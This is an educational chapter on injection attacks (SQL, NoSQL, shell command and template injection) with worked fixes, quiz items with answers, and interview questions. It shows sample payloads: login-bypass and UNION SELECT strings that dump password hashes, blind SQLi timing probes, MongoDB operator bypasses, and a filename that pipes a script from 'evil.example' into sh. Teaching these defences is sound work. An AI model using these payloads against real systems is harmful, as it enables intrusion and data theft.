title: Injection: SQL, NoSQL, Commands and Templates

Injection happens when user input is glued into something another program will run, such as a SQL query, a shell command or a template, so the input stops being data and becomes part of the code. This chapter shows how the attacks work and why the real fix is always the same: keep code and data apart.

## Cheat sheet

| Term | What it means |
| --- | --- |
| Injection | Input changes the meaning of a query or command it was glued into |
| Interpreter | The program that reads the code: the database, the shell, the template engine |
| SQL injection (SQLi) | Input changes a SQL query |
| Classic SQLi | `' OR 1=1--` and the result shows straight away |
| UNION-based | `UNION SELECT` adds the attacker's own rows, often from other tables |
| Blind SQLi | No data comes back; the attacker learns one yes/no (or one delay) at a time |
| Parameterised query | SQL with placeholders (`$1`, `?`); the values are sent separately and can never become code |
| Prepared statement | A query parsed once with placeholders, then run with values; one way of parameterising |
| ORM | A library that builds queries for you (Prisma, Sequelize, SQLAlchemy); safe until you use its raw SQL |
| NoSQL injection | Input that changes a NoSQL query, such as MongoDB operators `$ne`, `$gt`, `$where` |
| Command injection | Input reaches a shell: `; rm -rf /` |
| Template injection (SSTI) | Input becomes part of a server template and runs: `{{7*7}}` gives `49` |
| Allow list | Accept only values known to be good; refuse everything else |
| Least privilege | The app's database user can do only what the app needs |

> remember Words first: a **query** is a request to a database, written in a query language such as SQL. **Concatenation** means gluing strings together: `"a" + b`. A **placeholder** is a marked gap in a query (`$1` or `?`) that the database fills with a value. A **payload** is the attacker's input. **Sanitising** or **escaping** means changing special characters so they lose their meaning, which, as you will see, is not enough on its own.

## The one idea behind every injection

Every injection has the same shape: a program builds **code** (SQL, a shell command, a template) by gluing in **data** from a user. If the data contains characters that mean something to the interpreter, such as a quote, a semicolon or `{{`, the user is no longer just filling in a value. They are writing part of your code.

```js login.js, the bug
const sql = "SELECT id, name, role FROM users WHERE name = '" + req.body.name +
            "' AND password = '" + req.body.password + "'";
const { rows } = await db.query(sql);
```

The developer imagines a name like `alice`. The database sees whatever text arrives, and it cannot tell which parts the developer wrote and which parts the user typed.

> tip The fix is always to keep the two apart: send the code and the data **separately**, so the interpreter knows which is which. For SQL that is a parameterised query; for a shell it is an argument list; for templates it is passing variables to a fixed template.

## SQL injection: the classic attack

Type different names into the login below, and switch between a glued-together query and a parameterised one. The password is always the wrong one, `guess`:

```sim s05-query
name=always-true
build=concatenated
```

What each payload does to the concatenated query:

| Typed as the name | The query becomes | Effect |
| --- | --- | --- |
| `alice'--` | `... WHERE name = 'alice'--' AND password = ...` | The rest is a comment: logged in as alice, no password |
| `' OR 1=1--` | `... WHERE name = '' OR 1=1--' ...` | True for every row: logged in as the first user, often admin |
| `O'Brien` | `... WHERE name = 'O'Brien' ...` | Syntax error: a real customer cannot log in |

> trap Dialects differ, attackers know them all: `--` starts a comment in PostgreSQL, SQLite and SQL Server. MySQL needs a space after it (`-- `) or uses `#`. Never rely on "that payload would not work on our database".

### A login runs `"... WHERE email = '" + email + "' AND password_hash = '" + hash + "'"`. An attacker types `admin@shop.example'--` as the email. What happens?
level: easy
options: The login fails because the hash is wrong | The database escapes the quote | An error, because `--` is not valid SQL | The quote closes the email and `--` comments out the password check, so they log in as admin
answer: d
sim: s05-query name=comment build=concatenated
1. The query becomes `WHERE email = 'admin@shop.example'--' AND password_hash = '...'`.
2. Everything after `--` is a comment, so the only condition left is the email.
3. The admin's row comes back and the app logs the attacker in without a password.

### A customer called `O'Neil` cannot sign up; the server logs a SQL syntax error. What does this tell you?
level: easy
options: The database does not support apostrophes | Names must be ASCII only | The query is built by gluing strings, so it is also open to SQL injection | The form needs a longer field
answer: c
sim: s05-query name=apostrophe build=concatenated
1. The apostrophe in `O'Neil` closed the SQL string early, so the rest of the query was broken.
2. That only happens when user input is pasted into the SQL text.
3. If an apostrophe can break the query, a crafted input can change it. Switch to parameterised queries: they fix the bug and the hole together.

## UNION-based and blind SQL injection

Logging in is only the start. If the result of a query is shown on the page, `UNION SELECT` lets the attacker add rows from **any** table the database user can read:

```sql a search box that shows product names
-- the app's query, with the search term glued in
SELECT name, price FROM products WHERE name LIKE '%<term>%';

-- typed as the term:  x' UNION SELECT email, password_hash FROM users--
SELECT name, price FROM products WHERE name LIKE '%x' UNION SELECT email, password_hash FROM users--%';
```

The page now lists every email and password hash as if they were products. UNION needs the same number of columns with matching types, which the attacker finds by trial (`ORDER BY 3--`, `UNION SELECT NULL, NULL--`).

When nothing is shown, attackers use **blind** injection, asking yes/no questions:

```sql blind injection, one question at a time
-- boolean-based: does the page look different?
' AND substring((SELECT password_hash FROM users WHERE name = 'admin'), 1, 1) = 'a'--
-- time-based: does the response take 5 seconds?
'; SELECT CASE WHEN (SELECT count(*) FROM users) > 100 THEN pg_sleep(5) END--
```

It is slow, one character at a time, but tools like sqlmap automate it, so a few thousand requests can copy a whole table.

> trap "Our error messages are hidden, so SQLi cannot be exploited": hiding errors only stops error-based tricks. Blind injection needs nothing but a yes/no difference or a delay.

### The search page shows no errors and no data from the query, but a request with `' AND 1=1--` returns results and `' AND 1=2--` returns none. What has the attacker found?
level: medium
options: A boolean-based blind SQL injection: they can ask the database any yes/no question | Nothing useful, since no data is shown | A XSS hole | A time-based attack
answer: a
1. The two inputs differ only in a condition that is true or false.
2. The page changes with that condition, so the attacker's SQL is being run.
3. By replacing `1=1` with questions like "is the first letter of the admin's hash greater than m?", they can read any value, a bit at a time.

### Why does `UNION SELECT` need the same number of columns as the original query?
level: medium
options: SQL forbids UNION in a WHERE clause | UNION joins two result sets into one table, so both must have the same columns, in number and in compatible types | It only works on MySQL | UNION needs an index
answer: b
1. `UNION` stacks the rows of two queries into one result.
2. One table cannot have rows of different widths, so both sides must return the same number of columns, with types that fit.
3. Attackers find the count by trying `ORDER BY 1`, `ORDER BY 2`... until an error, or by adding `NULL` columns until it works.

## The fix: parameterised queries

A **parameterised query** sends the SQL text with placeholders, and the values in a separate list. The database parses the SQL **first**, so the structure is fixed before any value arrives. A value can contain any quote or keyword; it is only ever compared as a value.

```js login.js, node-postgres
const { rows } = await db.query(
  "SELECT id, name, role FROM users WHERE name = $1",
  [req.body.name]
);
// then check the password hash in code: await argon2.verify(rows[0].password_hash, req.body.password)
```

```python login.py, psycopg
cur.execute("SELECT id, name, role FROM users WHERE name = %s", (name,))
```

```js mysql2
const [rows] = await pool.execute("SELECT * FROM orders WHERE id = ? AND user_id = ?", [orderId, userId]);
```

> trap Placeholders are not string formatting: `%s` in psycopg is a placeholder, not Python string formatting. `cur.execute("... WHERE name = '%s'" % name)` glues the string yourself and is injectable. Pass the values as the second argument and never put quotes around the placeholder.

## Identifiers, ORMs and raw SQL

Placeholders stand for **values** only. You cannot use them for table names, column names, `ORDER BY` columns, `ASC`/`DESC` or SQL keywords. For those, use an **allow list**:

```js sort.js
const SORTABLE = { name: "name", price: "price", newest: "created_at" };
const column = SORTABLE[req.query.sort] ?? "name";       // only names you wrote
const dir = req.query.dir === "desc" ? "DESC" : "ASC";
const { rows } = await db.query(`SELECT * FROM products ORDER BY ${column} ${dir} LIMIT $1`, [20]);
```

**ORMs help, until you use raw SQL.** ORMs and query builders parameterise for you, but every one has a way to write raw SQL, and that is where injection comes back:

| Library | Safe | Dangerous |
| --- | --- | --- |
| Prisma | `prisma.user.findMany({ where: { id } })`, `$queryRaw` as a tagged template | `prisma.$queryRawUnsafe("... " + id)` |
| Sequelize | `User.findAll({ where: { name } })`, `replacements` | `sequelize.query("... '" + name + "'")` |
| Knex | `knex("users").where("name", name)`, `whereRaw("name = ?", [name])` | `whereRaw("name = '" + name + "'")` |
| SQLAlchemy | `select(User).where(User.name == name)`, `text("... :n")` with params | `text(f"... '{name}'")` |

### Which of these is safe from SQL injection?
level: easy
options: `db.query("SELECT * FROM users WHERE id = " + id)` | `db.query("SELECT * FROM users WHERE id = " + Number(id))` | `db.query("SELECT * FROM users WHERE id = $1", [id])` | `db.query("SELECT * FROM users WHERE id = '" + id.replace("'", "") + "'")`
answer: c
sim: s05-query name=always-true build=parameterised
1. The first glues `id` into the SQL text, so it is injectable (a template literal would be the same).
2. `Number(id)` happens to block injection for this one number, but it is fragile and easy to get wrong elsewhere.
3. Removing quotes by hand is a blocklist: `replace` only removes the first quote, and other contexts need no quote at all.
4. The placeholder sends `id` as a value, separately from the SQL, so it is safe whatever it contains.

### A products API takes `?sort=price` and builds `ORDER BY $1` with the value as a parameter. Sorting stops working. Why, and what is the fix?
level: hard
options: Parameters only stand for values, so it sorts by a constant text; map the input to an allow list of column names instead | Postgres does not support ORDER BY | The parameter must be quoted | Use `$queryRawUnsafe`
answer: a
1. `ORDER BY $1` with the value `'price'` sorts by the constant text "price", the same for every row, so the order does not change.
2. Column names are part of the SQL's structure and cannot be parameters.
3. Map the input to known column names with an allow list (`{ price: "price", name: "name" }`) and refuse anything else.

## NoSQL injection

Document databases do not use SQL, but the same mistake works. In MongoDB a filter is an **object**, and objects can hold **operators** like `$ne` (not equal), `$gt` (greater than), `$regex` and `$where`. Express happily turns a JSON body, or even a query string like `?pass[$ne]=`, into such objects.

```js login.js, the bug
const user = await users.findOne({ user: req.body.user, pass: req.body.pass });
// body: {"user": "alice", "pass": {"$ne": ""}}   ->   any password that is not empty
```

Pick a body and a server, and watch the filter that reaches the database:

```sim s05-nosql
body=ne-empty
guard=none
```

Defences:

- **Validate the shape** of every request with a schema, so a field that must be a string cannot be an object.
- Or **cast** values to the type you expect (`String(req.body.user)`).
- Turn on Mongoose's `sanitizeFilter` option, which strips `$` operators from filters built from input, or use a middleware such as `express-mongo-sanitize`.
- Never use `$where`, `mapReduce` or `$function` with user input: they run JavaScript on the database.

```js schema.js, with zod
import { z } from "zod";
const Login = z.object({ user: z.string().min(1).max(64), pass: z.string().min(1).max(200) });

app.post("/login", async (req, res) => {
  const body = Login.safeParse(req.body);
  if (!body.success) return res.status(400).json({ error: "bad request" });
  const user = await users.findOne({ user: body.data.user });   // then verify the password hash in code
  // ...
});
```

### A MongoDB login does `users.findOne({ user: req.body.user, pass: req.body.pass })`. Which body logs in as the first user without knowing any name or password?
level: medium
options: `{"user": "*", "pass": "*"}` | `{"user": {"$gt": ""}, "pass": {"$gt": ""}}` | `{"user": "admin", "pass": ""}` | `{"user": "' OR 1=1--"}`
answer: b
sim: s05-nosql body=gt-empty guard=none
1. `{"$gt": ""}` means "greater than the empty string", which every non-empty text is.
2. So both conditions match every document, and `findOne` returns the first, often the admin created first.
3. `*` is not a wildcard in MongoDB, and SQL payloads mean nothing to it.

### Your Express API checks `if (typeof req.body.pass !== "string") return res.sendStatus(400)`. Which attack does this stop?
level: easy
options: SQL injection through the name | XSS in the password field | Operator injection such as `{"$ne": ""}` in the password | Brute-force guessing
answer: c
sim: s05-nosql body=ne-empty guard=validate
1. Operator injection needs the field to be an **object** holding `$ne`, `$gt` or `$regex`.
2. Checking that it is a string refuses any object before it reaches the query.
3. It does nothing about guessing (rate limiting does) or other fields (validate every one, with a schema).

## Command injection

Command injection happens when input reaches a **shell**. The shell gives special meaning to `;`, `&&`, `|`, backticks and `$( )`, so a filename can run a second command.

```js thumbnail.js, the bug
import { exec } from "node:child_process";
exec(`convert uploads/${name} -resize 200x200 thumbs/${name}`);
// name = "x.png; curl https://evil.example/s.sh | sh"
```

The fix is to **not use a shell at all**: pass the program and an array of arguments. Each argument reaches the program as one value, whatever characters it holds.

```js thumbnail.js, the fix
import { execFile } from "node:child_process";
if (!/^[\w-]{1,64}\.(png|jpe?g)$/.test(name)) throw new Error("bad file name");   // allow list
execFile("convert", ["--", `uploads/${name}`, "-resize", "200x200", `thumbs/${name}`]);
```

> trap Argument injection: even without a shell, an argument that starts with `-` can be read as an option, such as a file named `--output=/etc/passwd`. Validate names with an allow list, and put `--` before file names when the program supports it. Better still, use a library (like `sharp` for images) instead of calling a program.

### A Node service runs `exec("ping -c 1 " + host)` with `host` from a form. What is the best fix?
level: medium
options: Remove semicolons from `host` | Wrap `host` in double quotes | Run the service as root so errors are clear | Validate `host` as a hostname or IP with an allow-list pattern and call `execFile("ping", ["-c", "1", host])` with no shell
answer: d
1. `exec` passes the whole string to a shell, so `;`, `&&`, `|` and `$( )` in `host` can run other commands.
2. Removing one character or adding quotes is a blocklist: `$(...)` works inside double quotes, and `|` or a newline works without `;`.
3. `execFile` runs the program directly with an argument array, so no shell ever reads the input, and the allow list keeps out option-like values.

## Template injection and other interpreters

**Server-side template injection** (SSTI) happens when user input becomes part of the **template itself** rather than a value passed into it. Template languages can call functions, so it usually leads to running code on the server.

```python greet.py, Flask
# the bug: the name is glued into the template
render_template_string("<h1>Hello " + name + "</h1>")       # name = "{{7*7}}" shows "Hello 49"
# the fix: a fixed template, with the name passed as a value (and auto-escaped)
render_template_string("<h1>Hello {{ name }}</h1>", name=name)
```

The same idea in other places, one line each:

- **LDAP injection**: `(&(uid=` + input + `))` with input `*)(uid=*))(|(uid=*` matches every user. Escape LDAP special characters or use a library's filter builder.
- **XPath injection**: `//user[name='` + input + `']` with `' or '1'='1` matches every node. Use parameterised XPath.
- **Header and log injection**: a newline (`\r\n`) in input can add fake headers or forge log lines. Refuse control characters.

### A page shows "Hello, 49" when a user sets their display name to `{{7*7}}`. What does that tell you?
level: medium
options: The page has XSS | The server puts the name into the template source and evaluates it, so it is open to template injection and probably code execution | The database added two numbers | The browser evaluated the braces
answer: b
1. `{{7*7}}` is template syntax. Showing `49` means the server's template engine ran it.
2. That happens only when the input is part of the template text, not a variable passed in.
3. Template engines can reach functions and objects, so this usually leads to running code on the server. Pass input as a variable into a fixed template.

## Defence in depth: validation, least privilege, and why escaping is not enough

Parameterising is the fix. These layers limit what a missed spot can do:

- **Validate input with allow lists and schemas**: types, lengths, formats (`^\d+$` for an id, an enum for a sort field). This is a second check, not a replacement for parameters: a valid name like `O'Brien` still contains a quote.
- **Least privilege**: the app's database user should only `SELECT`, `INSERT`, `UPDATE` and `DELETE` on its own tables. No `DROP`, no access to other schemas, no superuser, no file or shell functions. Then even a successful injection cannot destroy the database or read the billing system.
- **Hide details**: return generic errors to users and log the details, so error-based tricks give nothing away.
- **Watch for it**: a web application firewall and alerts on SQL errors can catch automated scans, but never treat them as the fix.

Why **escaping** alone (adding a backslash before quotes) is not enough:

| Where the input goes | Example | Why escaping fails |
| --- | --- | --- |
| A number, no quotes | `WHERE id = ` + escape(input) | `1 OR 1=1` has no quote to escape |
| An identifier | `ORDER BY ` + escape(input) | There is no string to stay inside |
| A different character set | Old multi-byte encodings | A byte can "eat" the escaping backslash |
| A second use (second-order) | A stored name used later in another query | It was escaped once, then used raw later |

> remember The rule: escaping tries to make dangerous data safe in one context. Parameterising never mixes data with code in the first place. Use parameters for values, allow lists for everything that cannot be a parameter.

### An app escapes quotes in every input, then builds `"SELECT * FROM orders WHERE id = " + escaped(id)`. Is it safe?
level: hard
options: Yes, escaping quotes stops all SQL injection | Yes, as long as the database is MySQL | No: the id is not inside quotes, so `1 OR 1=1` needs no quote and still changes the query | No, because ids must be strings
answer: c
1. Escaping only helps when the input sits inside a quoted string, where a quote would end it.
2. Here the value is a bare number. `1 OR 1=1` contains no quote, so escaping does nothing, and the query returns every order.
3. Use a parameter (`WHERE id = $1`), and validate that the id is a number as a second check.

### The app's database user owns every table and can run `DROP`. An attacker finds one SQL injection in the search page. Why does least privilege matter here?
level: easy
options: It does not; injection is game over anyway | With a user limited to SELECT on the product tables, the same hole could not read the users table or drop anything | Least privilege stops the injection itself | It makes queries faster
answer: b
1. Injected SQL runs with the permissions of the app's database user.
2. A user that owns everything lets the attacker read every table, change data and drop tables.
3. A search feature only needs to read products. With only that permission, the same bug leaks far less. It limits damage; parameterising is still the fix.

## Interview questions

### What is SQL injection, and how do you prevent it? *
level: easy
**SQL injection** is when user input is pasted into a SQL query, so special characters like `'` and keywords like `OR` change the query's meaning. With it an attacker can log in without a password, read any table (`UNION SELECT`), change or delete data, and on some databases run commands.

Prevention, in order:

1. **Parameterised queries** (prepared statements) for every value: `db.query("... WHERE id = $1", [id])`. The SQL is parsed before the values arrive, so a value can never become code.
2. **Allow lists** for anything that cannot be a parameter: table and column names, `ORDER BY`, `ASC`/`DESC`.
3. **ORMs** used without their raw-SQL escape hatches, or with their safe parameterised forms.
4. **Defence in depth**: input validation, a least-privilege database user, generic error messages, monitoring.

### Why do parameterised queries prevent SQL injection, when escaping does not always? *
level: medium
With a parameterised query, the client sends the SQL text with placeholders and the values **separately**. The database parses and plans the SQL first, so its structure is fixed, then binds the values as data. Whatever a value contains, quotes, `OR`, `--`, it can only ever be compared as a value.

Escaping instead tries to make data safe **inside** the SQL text, and depends on the context:

- a number with no quotes around it (`WHERE id = 1 OR 1=1`) has nothing to escape;
- identifiers and keywords (`ORDER BY`) cannot be escaped into safety;
- character set bugs have let a multi-byte character swallow the escaping backslash;
- one forgotten call, or data escaped once and used raw later (second-order), is enough.

Follow-up: some drivers emulate parameters by escaping on the client; real server-side binding is stronger, and either is far safer than building strings by hand.

### What is blind SQL injection?
level: medium
Blind SQLi is injection where the page shows **no query results and no errors**, so the attacker learns one bit at a time:

- **Boolean-based**: inject a condition (`' AND substring(password_hash,1,1)='a'--`) and see whether the page changes (results versus no results, 200 versus 404).
- **Time-based**: inject a delay that depends on a condition (`pg_sleep(5)`, `SLEEP(5)`, `WAITFOR DELAY`) and time the response.
- **Out-of-band**: make the database contact a server the attacker controls (DNS or HTTP), where the database allows it.

It is slow, but tools like sqlmap automate it, so hiding errors is no defence. The fix is the same: parameterised queries. Rate limits and alerts on unusual query timing help to spot it.

### Do ORMs make you immune to SQL injection?
level: medium
No, they make the **default** safe. Their normal APIs parameterise for you, so `User.findAll({ where: { email } })` is safe. Injection comes back when you:

- use raw SQL with string building: `sequelize.query("... '" + x + "'")`, `prisma.$queryRawUnsafe(...)`, `knex.whereRaw("a = '" + x + "'")`;
- pass user input as **column names**, sort keys or operator objects (some ORMs accept `{ [field]: value }` or operators straight from the request);
- build fragments with `literal()`-style helpers.

Use the ORM's parameterised raw forms (Prisma's `$queryRaw` tagged template, `whereRaw("a = ?", [x])`, `replacements`), and allow lists for identifiers.

### What is NoSQL injection? Give a MongoDB example. *
level: medium
NoSQL databases take queries as **objects**, and objects can contain **operators**. If request data goes straight into a filter, an attacker sends an operator instead of a value:

```js
// vulnerable
users.findOne({ user: req.body.user, pass: req.body.pass });
// attacker's body
{ "user": "admin", "pass": { "$ne": "" } }      // any non-empty password matches
```

Express also turns query strings like `?pass[$ne]=` into objects, so it is not only JSON APIs. Other risks: `$regex` (guess a value letter by letter) and `$where` or `$function` (run JavaScript on the database).

Prevention: validate every body with a schema (fields must be strings), cast to expected types, turn on Mongoose's `sanitizeFilter` or strip keys starting with `$`, never pass `req.body` or `req.query` straight into a query, and never use `$where` with input. And, as always, look up the user by name and verify the password hash in code instead of matching the password in the query.

### What is command injection and how do you avoid it?
level: medium
Command injection is when user input is placed into a **shell command**. The shell reads `;`, `&&`, `|`, backticks, `$( )` and newlines as instructions, so `file.png; rm -rf /` runs a second command with the app's permissions.

Avoid it by:

1. **Not calling a program at all** when a library exists (image processing, archives, DNS lookups).
2. If you must, **no shell**: `execFile`/`spawn` in Node, `subprocess.run([...], shell=False)` in Python, with arguments as an array.
3. **Allow-list validation** of every argument, and `--` before file names, to stop arguments that start with `-` being read as options (argument injection).
4. Run the process with **least privilege** (its own user, no secrets in its environment, a container).

### What is server-side template injection?
level: hard
SSTI happens when user input becomes part of a **template's source** instead of a value passed into it, for example `render_template_string("Hello " + name)`. The template engine then evaluates whatever template syntax the input holds.

- A quick test is `{{7*7}}` or `${7*7}`: if the page shows `49`, the input is being evaluated.
- Template languages can reach objects, attributes and functions, so in Jinja2, Twig, Freemarker, Velocity and others, SSTI usually leads to **remote code execution** on the server.

Prevention: never build templates from user input; keep templates fixed and pass input as variables (which are also auto-escaped). If users must write templates (email designers, for example), use a **logic-less** engine (like Mustache) or a sandboxed one, and treat it as a high-risk feature.

### How would you find and fix injection in an existing codebase?
level: hard
Finding it:

- **Search** for string-built queries and commands: `query(` with `+` or template literals, `$queryRawUnsafe`, `whereRaw`, `literal(`, `exec(`, `shell=True`, `render_template_string`, `eval`, `$where`.
- Run **static analysis** (Semgrep, CodeQL) with injection rules, and **dependency** scanning for vulnerable drivers.
- **Test** with a dynamic scanner (OWASP ZAP, Burp) and sqlmap against a staging copy; watch the database logs for syntax errors.

Fixing it:

1. Replace every string-built query with parameters; allow lists for identifiers.
2. Validate request shapes with schemas at the edge of the API.
3. Shrink the database user's permissions; separate users for reporting or migrations.
4. Add a lint rule or code review checklist so new string-built queries are caught, and regression tests with payloads like `' OR 1=1--`.

Then rotate any secrets the hole may have exposed, and check the logs for past exploitation.
